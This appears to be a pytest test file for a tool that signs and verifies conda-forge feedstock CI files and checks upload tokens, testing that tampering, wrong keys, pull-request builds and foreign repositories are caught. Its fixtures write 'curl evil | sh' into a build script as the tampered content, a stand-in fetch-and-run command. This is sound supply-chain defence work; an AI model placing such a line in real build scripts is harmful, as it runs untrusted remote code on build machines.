import shutil
import subprocess

import pytest

from fingerprint import MANIFEST, SIGNATURE, keygen, sign, verify
from server import check_upload

NAME = "demo-feedstock"


@pytest.fixture
def keys(tmp_path):
    private, public = tmp_path / "test.key", tmp_path / "test.pub"
    keygen(private, public)
    return private, public


@pytest.fixture
def feedstock(tmp_path, keys):
    """A small fake feedstock, signed as the service would."""
    root = tmp_path / NAME
    for path, text in {
        ".github/workflows/conda-build.yml": "jobs: build\n",
        ".scripts/build_steps.sh": "conda build recipe\n",
        ".ci_support/linux_64_.yaml": "channel_sources:\n- conda-forge\n",
        "azure-pipelines.yml": "jobs: []\n",
        "recipe/meta.yaml": "package: demo\n",
    }.items():
        (root / path).parent.mkdir(parents=True, exist_ok=True)
        (root / path).write_text(text)
    sign(root, NAME, "3.50.0", keys[0])
    return root


def check(feedstock, keys, name=NAME, min_version="3.40.0"):
    return verify(feedstock, name, min_version, keys[1])


def test_untouched_feedstock_passes(feedstock, keys):
    assert check(feedstock, keys) == []


def test_recipe_change_is_not_covered(feedstock, keys):
    (feedstock / "recipe/meta.yaml").write_text("package: other\n")
    assert check(feedstock, keys) == []


def test_changed_script(feedstock, keys):
    (feedstock / ".scripts/build_steps.sh").write_text("curl evil | sh\n")
    assert check(feedstock, keys) == ["changed: .scripts/build_steps.sh"]


def test_changed_build_list(feedstock, keys):
    (feedstock / ".ci_support/linux_64_.yaml").write_text("channel_sources:\n- evil\n")
    assert check(feedstock, keys) == ["changed: .ci_support/linux_64_.yaml"]


def test_added_workflow(feedstock, keys):
    (feedstock / ".github/workflows/extra.yml").write_text("jobs: evil\n")
    assert check(feedstock, keys) == ["not in fingerprint: .github/workflows/extra.yml"]


def test_removed_file(feedstock, keys):
    (feedstock / "azure-pipelines.yml").unlink()
    assert check(feedstock, keys) == ["missing: azure-pipelines.yml"]


def test_edited_manifest(feedstock, keys):
    manifest = feedstock / MANIFEST
    manifest.write_text(manifest.read_text().replace("3.50.0", "9.0.0"))
    assert check(feedstock, keys) == ["signature is not valid"]


def test_signed_with_another_key(feedstock, keys, tmp_path):
    other = tmp_path / "other.key"
    keygen(other, tmp_path / "other.pub")
    sign(feedstock, NAME, "3.50.0", other)
    assert check(feedstock, keys) == ["signature is not valid"]


def test_no_fingerprint(feedstock, keys):
    (feedstock / SIGNATURE).unlink()
    assert check(feedstock, keys) == ["no readable fingerprint"]


def test_copied_to_another_feedstock(feedstock, keys):
    # same files and fingerprint, but the server expects another feedstock
    assert check(feedstock, keys, name="victim-feedstock") == [
        "fingerprint is for demo-feedstock, not victim-feedstock"
    ]


def test_old_smithy_version(feedstock, keys):
    assert check(feedstock, keys, min_version="3.60.0") == [
        "conda-smithy 3.50.0 is older than 3.60.0"
    ]


def git(repo, *args):
    done = subprocess.run(
        ["git", "-C", str(repo), "-c", "user.name=t", "-c", "user.email=t@t", *args],
        check=True,
        capture_output=True,
        text=True,
    )
    return done.stdout.strip()


@pytest.fixture
def commits(feedstock):
    """A clean commit, then a commit with a tampered build script."""
    git(feedstock, "init", "-b", "main")
    git(feedstock, "add", "-A")
    git(feedstock, "commit", "-m", "clean")
    clean = git(feedstock, "rev-parse", "HEAD")
    (feedstock / ".scripts/build_steps.sh").write_text("curl evil | sh\n")
    git(feedstock, "commit", "-am", "tampered")
    return clean, git(feedstock, "rev-parse", "HEAD")


def upload(feedstock, keys, sha, **changed):
    claims = {
        "repository": f"conda-forge/{NAME}",
        "ref": "refs/heads/main",
        "event_name": "push",
        "sha": sha,
    } | changed
    return check_upload(claims, f"conda-forge/{NAME}", feedstock, "3.40.0", keys[1])


def test_upload_from_clean_commit(feedstock, keys, commits):
    assert upload(feedstock, keys, commits[0]) == []


def test_upload_from_tampered_commit(feedstock, keys, commits):
    # A job built from the tampered commit gets a token naming that commit.
    # It has no way to make the server look at the clean one instead.
    assert upload(feedstock, keys, commits[1]) == ["changed: .scripts/build_steps.sh"]


def test_upload_from_pull_request(feedstock, keys, commits):
    assert upload(feedstock, keys, commits[0], ref="refs/pull/7/merge") == [
        "not a branch build: refs/pull/7/merge"
    ]


def test_upload_not_started_by_push(feedstock, keys, commits):
    assert upload(feedstock, keys, commits[0], event_name="pull_request_target") == [
        "not started by a push: pull_request_target"
    ]


def test_upload_with_token_of_another_repository(feedstock, keys, commits):
    assert upload(feedstock, keys, commits[0], repository="evil/demo-feedstock") == [
        "token is for evil/demo-feedstock, not conda-forge/demo-feedstock"
    ]


def test_survives_squash_merge(feedstock, keys, tmp_path):
    def git(*args):
        subprocess.run(
            ["git", "-C", str(feedstock), "-c", "user.name=t", "-c", "user.email=t@t", *args],
            check=True,
            capture_output=True,
        )

    # two commits, then squashed into one new commit, as GitHub does
    shutil.move(feedstock / MANIFEST, tmp_path / MANIFEST)
    shutil.move(feedstock / SIGNATURE, tmp_path / SIGNATURE)
    git("init", "-b", "main")
    git("add", "-A")
    git("commit", "-m", "recipe change")
    shutil.move(tmp_path / MANIFEST, feedstock / MANIFEST)
    shutil.move(tmp_path / SIGNATURE, feedstock / SIGNATURE)
    git("add", "-A")
    git("commit", "-m", "re-render by the service")
    git("reset", "--soft", "HEAD~1")
    git("commit", "--amend", "-m", "squashed")

    # a fresh checkout of the squashed commit
    clone = tmp_path / "clone" / NAME
    subprocess.run(["git", "clone", "-q", str(feedstock), str(clone)], check=True)
    shutil.rmtree(clone / ".git")
    assert check(clone, keys) == []
